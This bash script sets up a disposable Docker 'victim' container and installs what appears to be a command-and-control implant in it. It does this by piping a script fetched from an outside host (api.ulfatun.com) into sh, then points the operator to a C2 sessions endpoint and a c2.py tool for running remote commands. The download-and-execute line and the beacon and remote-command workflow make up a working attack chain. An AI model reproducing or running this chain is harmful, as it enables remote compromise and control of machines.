#!/usr/bin/env bash
# Disposable Docker victim for the public gateway.
#   ./victim_docker.sh <name> [slug]     start a victim
#   ./victim_docker.sh rm <name>         remove it
set -u
if [ "${1:-}" = "rm" ]; then
  NAME="${2:?name}"
  SUDO=""; docker info >/dev/null 2>&1 || SUDO="sudo"
  $SUDO docker rm -f "$NAME" >/dev/null 2>&1
  rm -f "/tmp/vmid-$NAME"
  echo "[victim] $NAME removed"
  exit 0
fi

NAME="${1:-victim02}"
SLUG="${2:-docker-victim}"
MID="$(python3 -c 'import secrets;print(secrets.token_hex(16))')"
SUDO=""; docker info >/dev/null 2>&1 || SUDO="sudo"

printf '%s' "$MID" > "/tmp/vmid-$NAME"
$SUDO docker rm -f "$NAME" >/dev/null 2>&1
$SUDO docker run -d --name "$NAME" --hostname "$NAME" \
  -v "/tmp/vmid-$NAME:/etc/machine-id:ro" \
  python:3.12-alpine sleep infinity >/dev/null
$SUDO docker exec -d "$NAME" sh -c \
  "wget -qO- 'https://api.ulfatun.com/v1/setup.sh?os=linux&lang=id&slug=$SLUG' | sh"

echo "[victim] $NAME up   machine-id=$MID"
echo "[victim] beacon 60-180s, then:"
echo "         curl -s https://c2.ulfatun.com/sessions"
echo "         python3 c2.py run \"whoami; hostname; cat /etc/machine-id\""
